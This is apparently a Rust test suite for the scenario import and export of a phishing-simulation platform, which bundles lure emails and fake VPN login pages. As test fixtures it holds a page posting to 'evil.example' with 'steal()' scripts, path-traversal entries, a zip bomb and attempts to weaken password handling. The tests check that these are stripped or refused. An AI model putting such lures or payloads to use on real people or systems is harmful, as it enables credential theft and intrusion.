//! Scenarios as files.

use std::io::{Cursor, Read, Write};

use serde_json::{Value, json};
use siphon_core::pages::bundle::{Bundle, Email, Page, read, write};
use siphon_core::pages::{Files, StageField, check, file};
use siphon_protocol::rules::{About, Handling, Known, Rule, Test, Then};
use uuid::Uuid;
use zip::ZipWriter;
use zip::write::SimpleFileOptions;

const PNG: &[u8] = b"\x89PNG\r\n\x1a\n made up";
const ASK: &str = "<!DOCTYPE html>\n<p>Żółć</p><form><input name=home><img src=\"img/a b.png\">\
    <button>Go</button></form>";
const LOGIN: &str =
    "<form><input name=user><input type=password name=pass><button>Go</button></form>";

fn field(name: &str, label: &str, handling: Handling) -> StageField {
    StageField {
        name: name.into(),
        label: label.into(),
        handling,
    }
}

fn files(all: &[(&str, &[u8])]) -> Files {
    let all = all.iter();
    all.map(|(path, data)| (path.to_string(), file(path, data.to_vec())))
        .collect()
}

fn scenario() -> Bundle {
    let (first, second) = (Uuid::new_v4(), Uuid::new_v4());
    let rule = |test, then| Rule {
        about: About::Field {
            field: "home".into(),
        },
        test,
        then,
    };
    let message = "Say yes or no.".to_string();
    Bundle {
        name: "Praca zdalna".into(),
        description: "Ankieta".into(),
        language: "pl".into(),
        tags: vec!["Awareness".into(), "Praca zdalna".into()],
        redirect_url: Some("https://www.example.com/".into()),
        email: Some(Email {
            subject: "Hello {{ first_name }}".into(),
            html: "<a href=\"{{ link }}\">Go</a><img src=\"email.html.png\">".into(),
            text: "Go to {{ link }}".into(),
            files: files(&[("email.html.png", PNG)]),
            ..Email::default()
        }),
        pages: vec![
            Page {
                id: first,
                name: "Question 1/2".into(),
                slug: "question".into(),
                html: ASK.into(),
                fields: vec![field("home", "At home?", Handling::RecordOnly)],
                rules: vec![
                    rule(Test::Empty, Then::AskAgain { message }),
                    rule(Test::Equals("no".into()), Then::GoTo { stage: second }),
                    rule(Test::NotEmpty, Then::Finish),
                ],
                files: files(&[
                    ("img/a b.png", PNG),
                    (".x/page.html", b"<p>"),
                    ("page.html", b"<p>"),
                ]),
                ..Page::default()
            },
            Page {
                id: second,
                name: "Login".into(),
                slug: "login".into(),
                html: LOGIN.into(),
                service_kind: Some("vpn".into()),
                fields: vec![
                    field("user", "User", Handling::Username),
                    field("pass", "Password", Handling::Password),
                ],
                ..Page::default()
            },
        ],
    }
}

fn entries(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    let mut zip = zip::ZipArchive::new(Cursor::new(data)).unwrap();
    let mut all = Vec::new();
    for number in 0..zip.len() {
        let mut file = zip.by_index(number).unwrap();
        let mut content = Vec::new();
        file.read_to_end(&mut content).unwrap();
        all.push((file.name().unwrap().to_string(), content));
    }
    all
}

fn zipped(entries: &[(String, Vec<u8>)]) -> Vec<u8> {
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, data) in entries {
        let options = SimpleFileOptions::default();
        zip.start_file(name.as_str(), options).unwrap();
        zip.write_all(data).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

/// The file of [`scenario`] with another `scenario.json` and more entries.
fn changed(change: impl Fn(&mut Value), more: &[(&str, &[u8])]) -> Vec<u8> {
    let mut all = entries(&write(&scenario()).unwrap());
    let written = all.iter_mut().find(|(name, _)| name == "scenario.json");
    let (_, content) = written.unwrap();
    let mut json: Value = serde_json::from_slice(content).unwrap();
    change(&mut json);
    *content = serde_json::to_vec(&json).unwrap();
    for (name, data) in more {
        all.retain(|(there, _)| there != name);
        all.push((name.to_string(), data.to_vec()));
    }
    zipped(&all)
}

fn refused(data: &[u8]) -> String {
    match read(data) {
        Ok(_) => panic!("this was read"),
        Err(e) => e.message(),
    }
}

/// The version in `scenario.json`.
fn version(data: &[u8]) -> Value {
    let all = entries(data);
    let index = all.iter().find(|(name, _)| name == "scenario.json");
    let index: Value = serde_json::from_slice(&index.unwrap().1).unwrap();
    index["siphon_scenario"].clone()
}

#[test]
fn rules_about_people_go_along() {
    let mut old = scenario();
    let data = write(&old).unwrap();
    assert_eq!(version(&data), 1);
    let about = About::Person {
        person: Known::Department,
    };
    let test = Test::OneOf(vec!["HR".into(), "IT".into()]);
    let then = Then::GoTo {
        stage: old.pages[1].id,
    };
    old.pages[0].rules.push(Rule { about, test, then });
    let data = write(&old).unwrap();
    // An older SIPHON says that it is too old, and nothing about a damaged file.
    assert_eq!(version(&data), 2);
    let new = read(&data).unwrap();
    let rule = new.pages[0].rules.last().unwrap();
    assert_eq!(rule.person(), Some(Known::Department));
    let (first, second) = (&old.pages[0].rules[3], new.pages[1].id);
    assert_eq!(rule.test, first.test);
    assert_eq!(rule.then, Then::GoTo { stage: second });
}

#[test]
fn attachments_go_along() {
    let mut old = scenario();
    let email = old.email.as_mut().unwrap();
    let (id, own, left) = (Uuid::new_v4(), Uuid::new_v4(), Uuid::new_v4());
    let (path, unused) = (
        format!("attachments/{own}.svg"),
        format!("attachments/{left}.svg"),
    );
    let svg = b"<svg xmlns=\"http://www.w3.org/2000/svg\"/>".to_vec();
    for path in [&path, &unused] {
        email.files.insert(path.clone(), file(path, svg.clone()));
    }
    let all = json!([
        {"id": id, "kind": "ics", "name": "invite.ics", "title": "Audit", "days": 2,
         "time": "10:00", "minutes": 30},
        {"id": own, "kind": "own", "name": "Plan.svg", "file": path},
    ]);
    email.attachments = serde_json::from_value(all).unwrap();
    let data = write(&old).unwrap();
    assert_eq!(write(&old).unwrap(), data);
    // An older SIPHON would leave them out without a word.
    assert_eq!(version(&data), 3);
    let whole = zipped(&entries(&data));
    for id in [id, own, left].map(|id| id.to_string()) {
        let packed = entries(&whole).into_iter();
        let mut found = packed.filter(|(name, data)| {
            name.contains(&id) || String::from_utf8_lossy(data).contains(&id)
        });
        assert!(found.next().is_none(), "{id}");
    }
    let new = read(&data).unwrap().email.unwrap();
    let old = old.email.unwrap();
    assert_eq!(new.attachments.len(), 2);
    let mut invite = new.attachments[0].clone();
    assert_ne!(invite.id, id);
    invite.id = id;
    assert_eq!(invite, old.attachments[0]);
    let plan = &new.attachments[1];
    assert_eq!(plan.file, format!("attachments/{}.svg", plan.id));
    assert_eq!(new.files[&plan.file].data, svg);
    // The picture and the drawing, but not what nobody used.
    assert_eq!(new.files.len(), 2);
}

#[test]
fn what_is_written_can_be_read() {
    let old = scenario();
    let data = write(&old).unwrap();
    assert_eq!(write(&old).unwrap(), data);
    let new = read(&data).unwrap();
    let about = |b: &Bundle| {
        let texts = [&b.name, &b.description, &b.language].map(String::clone);
        (texts, b.tags.clone(), b.redirect_url.clone())
    };
    assert_eq!(about(&new), about(&old));
    // Older versions wrote no tags.
    let without = |index: &mut Value| drop(index.as_object_mut().unwrap().remove("tags"));
    let earlier = read(&changed(without, &[])).unwrap();
    assert_eq!(earlier.name, old.name);
    assert!(earlier.tags.is_empty());
    let (old_email, email) = (old.email.as_ref().unwrap(), new.email.as_ref().unwrap());
    assert_eq!(email.subject, old_email.subject);
    assert_eq!(
        (&email.html, &email.text),
        (&old_email.html, &old_email.text)
    );
    assert_eq!(email.files, old_email.files);
    for (new, old) in new.pages.iter().zip(&old.pages) {
        assert_ne!(new.id, old.id);
        assert_eq!((&new.name, &new.slug), (&old.name, &old.slug));
        assert_eq!((&new.html, &new.fields), (&old.html, &old.fields));
        assert_eq!(
            (&new.service_kind, &new.files),
            (&old.service_kind, &old.files)
        );
        assert_eq!(new.report, Default::default());
    }
    let stage = new.pages[1].id;
    assert_eq!(new.pages.len(), 2);
    assert_eq!(new.pages[0].rules[1].then, Then::GoTo { stage });
    let mut others = new.pages[0].rules.iter().zip(&old.pages[0].rules);
    assert!(others.all(|(new, old)| (&new.about, &new.test) == (&old.about, &old.test)));

    // Whoever opens it finds pages and files as a browser needs them, and nothing about its source.
    let all = entries(&data);
    let names: Vec<&str> = all.iter().map(|(name, _)| name.as_str()).collect();
    let expected = [
        "scenario.json",
        "email/email.html",
        "email/email.txt",
        "email/email.html.png",
        "pages/01-question/page-2.html",
        "pages/01-question/.x/page.html",
        "pages/01-question/img/a b.png",
        "pages/01-question/page.html",
        "pages/02-login/page.html",
    ];
    assert_eq!(names, expected);
    let json: Value = serde_json::from_slice(&all[0].1).unwrap();
    assert_eq!(json["siphon_scenario"], 1);
    let rule = json!({"field": "home", "test": {"is": "equals", "value": "no"},
                      "then": {"do": "go_to", "page": 2}});
    assert_eq!(json["pages"][0]["rules"][1], rule);
    assert_eq!(json["pages"][1]["service_kind"], "vpn");
    for page in &old.pages {
        assert!(!String::from_utf8_lossy(&all[0].1).contains(&page.id.to_string()));
    }

    // Somebody packs the folder again, on a Mac.
    let again: Vec<(String, Vec<u8>)> = all
        .iter()
        .map(|(name, data)| (format!("Praca zdalna/{name}"), data.clone()))
        .chain([("__MACOSX/Praca zdalna/._scenario.json".into(), vec![1])])
        .chain([("Praca zdalna/pages/01-question/.DS_Store".into(), vec![1])])
        .collect();
    let new = read(&zipped(&again)).unwrap();
    assert_eq!(new.pages[0].files, old.pages[0].files);

    // A scenario can be empty, too.
    let empty = Bundle {
        name: "Empty".into(),
        ..Bundle::default()
    };
    let new = read(&write(&empty).unwrap()).unwrap();
    assert!(new.email.is_none() && new.pages.is_empty() && new.redirect_url.is_none());
}

#[test]
fn a_file_is_a_page_from_a_stranger() {
    let page = "<form action=\"https://evil.example/x\"><input name=home>\
        <script>steal()</script><script src=lib.js></script><p>{{ nope }}<button>Go</button></form>";
    let data = changed(
        |_| {},
        &[
            ("pages/01-question/page-2.html", page.as_bytes()),
            ("pages/01-question/lib.js", b"steal()"),
        ],
    );
    let read_again = read(&data).unwrap();
    let page = &read_again.pages[0];
    for gone in ["evil.example", "<script", "steal"] {
        assert!(!page.html.contains(gone), "{}", page.html);
    }
    assert_eq!(page.report.scripts.len(), 2);
    assert!(page.files.contains_key("lib.js"));
    let told = page.report.changed.join(" ");
    assert!(told.contains("evil.example"), "{told}");
    // Nobody can use it like this, and the page says why.
    assert!(check(&page.html, &page.fields)[0].text.contains("nope"));

    // Nobody gets passwords into the open answers with a file.
    let data = changed(
        |json| {
            json["pages"][1]["fields"][1]["handling"] = json!("keep");
            json["pages"][1]["fields"][0]["handling"] = json!("record_only");
        },
        &[],
    );
    let page = read(&data).unwrap().pages.remove(1);
    let handling: Vec<Handling> = page.fields.iter().map(|f| f.handling).collect();
    assert_eq!(handling, [Handling::RecordOnly, Handling::Password]);
    assert!(page.report.changed.join(" ").contains("“Password”"));

    // Nor whole ones beside others that are left out.
    let data = changed(
        |json| {
            json["pages"][1]["fields"][0]["handling"] = json!("masked_password");
            json["pages"][1]["fields"][1]["handling"] = json!("password");
        },
        &[],
    );
    let page = read(&data).unwrap().pages.remove(1);
    let handling: Vec<Handling> = page.fields.iter().map(|f| f.handling).collect();
    assert_eq!(handling, [Handling::MaskedPassword; 2]);
}

#[test]
fn a_wrong_file_is_refused_with_its_reason() {
    let same = |_: &mut Value| {};
    let many: Vec<String> = (0..1000)
        .map(|n| format!("pages/02-login/{n}.txt"))
        .collect();
    let many: Vec<(&str, &[u8])> = many.iter().map(|name| (name.as_str(), &b"x"[..])).collect();
    let page = json!({"name": "P", "slug": "p", "html": "email/email.html"});
    type Case<'a> = (Vec<u8>, &'a str);
    let cases: Vec<Case<'_>> = vec![
        (b"<p>Page".to_vec(), "not a scenario"),
        (Vec::new(), "not a scenario"),
        (write(&scenario()).unwrap()[..400].to_vec(), "damaged"),
        (
            zipped(&[("page.html".into(), b"<p>".to_vec())]),
            "no scenario.json",
        ),
        (changed(same, &[("scenario.json", b"{")]), "scenario.json"),
        (changed(same, &[("scenario.json", b"[]")]), "scenario.json"),
        (
            changed(|j| j["siphon_scenario"] = json!(4), &[]),
            "newer SIPHON",
        ),
        (
            changed(|j| j["siphon_scenario"] = json!("1"), &[]),
            "scenario.json",
        ),
        (
            changed(|j| j["pages"] = json!(vec![page.clone(); 21]), &[]),
            "up to 20 pages",
        ),
        (
            changed(|j| j["pages"][0]["html"] = json!("gone.html"), &[]),
            "gone.html",
        ),
        (
            changed(|j| j["email"]["text"] = json!("gone.txt"), &[]),
            "gone.txt",
        ),
        (
            changed(|j| j["pages"][1]["slug"] = json!("question"), &[]),
            "same address",
        ),
        (
            changed(|j| j["pages"][1]["service_kind"] = json!("bank"), &[]),
            "bank",
        ),
        (
            changed(
                |j| j["pages"][0]["rules"][1]["then"]["page"] = json!(3),
                &[],
            ),
            "page 3",
        ),
        (
            changed(
                |j| j["pages"][0]["rules"][1]["then"]["page"] = json!(0),
                &[],
            ),
            "page 0",
        ),
        (changed(|j| j["name"] = json!("a\0b"), &[]), "number 0"),
        (
            changed(same, &[("pages/02-login/page.html", b"a\0b")]),
            "number 0",
        ),
        (changed(same, &[("../up.txt", b"x")]), "somewhere else"),
        (changed(same, &[("/root.txt", b"x")]), "somewhere else"),
        (changed(same, &many), "1000 files"),
        (
            changed(same, &[("pages/02-login/large.png", &vec![0; 3 << 20])]),
            "large.png",
        ),
        // It says little about pages and rules, and all of it is shown again and again.
        (
            changed(
                |j| j["pages"][0]["rules"][0]["then"]["message"] = json!("x".repeat(5 << 20)),
                &[],
            ),
            "scenario.json has 5 MB",
        ),
        (
            changed(|j| j["more"] = json!(vec![0; 3 << 20]), &[]),
            "scenario.json has 6 MB",
        ),
    ];
    for (data, reason) in cases {
        let message = refused(&data);
        assert!(message.contains(reason), "{reason}: {message}");
        assert!(message.len() < 300, "{message}");
    }
}

#[test]
fn a_file_cannot_fill_the_memory() {
    // Little to upload, and more than 100 MB to unpack.
    let zeros = vec![0; 60 << 20];
    let data = changed(|_| {}, &[("a.bin", &zeros), ("b.bin", &zeros)]);
    assert!(data.len() < 1 << 20);
    assert!(refused(&data).contains("100 MB"));

    // Every page would get all of these files.
    let pictures: Vec<(String, Vec<u8>)> = (0..4)
        .map(|n| (format!("all/{n}.png"), vec![0; 2 << 20]))
        .collect();
    let pages: Vec<(String, Vec<u8>)> = (0..20)
        .map(|n| (format!("all/{n}.html"), b"<p>".to_vec()))
        .collect();
    let more = pages.iter().chain(&pictures);
    let more: Vec<(&str, &[u8])> = more.map(|(n, d)| (n.as_str(), d.as_slice())).collect();
    let every = |n| json!({"name": "P", "slug": format!("p{n}"), "html": format!("all/{n}.html")});
    let shared = |count: usize| {
        let pages: Vec<Value> = (0..count).map(every).collect();
        changed(move |j| j["pages"] = json!(pages), &more)
    };
    assert!(refused(&shared(20)).contains("100 MB"));
    assert_eq!(read(&shared(10)).unwrap().pages.len(), 10);

    // Two entries of one name: one is seen, the other one is read.
    let mut all = entries(&write(&scenario()).unwrap());
    all.push(("a1.txt".into(), b"x".to_vec()));
    all.push(("a2.txt".into(), b"x".to_vec()));
    let mut data = zipped(&all);
    while let Some(at) = data.windows(6).position(|w| w == b"a2.txt") {
        data[at + 1] = b'1';
    }
    assert!(refused(&data).contains("twice"));
}

#[test]
fn only_what_can_be_read_is_written() {
    let mut large = scenario();
    let page = large.pages[1].clone();
    let picture = vec![7; 2 << 20];
    large.pages = (0..12)
        .map(|n| Page {
            id: Uuid::new_v4(),
            slug: format!("p{n}"),
            files: (0..5)
                .map(|n| (format!("{n}.png"), file("a.png", picture.clone())))
                .collect(),
            ..page.clone()
        })
        .collect();
    let message = write(&large).unwrap_err().message();
    assert!(message.contains("100 MB"), "{message}");

    let mut long = scenario();
    let message = "x".repeat(5 << 20);
    long.pages[0].rules[0].then = Then::AskAgain { message };
    let message = write(&long).map(|_| ()).unwrap_err().message();
    assert!(message.contains("rules"), "{message}");

    // This is no character with the number 0.
    let mut path = scenario();
    path.name = "C:\\u0000".into();
    assert_eq!(read(&write(&path).unwrap()).unwrap().name, path.name);

    let mut lost = scenario();
    lost.pages.remove(1);
    let message = write(&lost).unwrap_err().message();
    assert!(message.contains("Question 1/2"), "{message}");
}
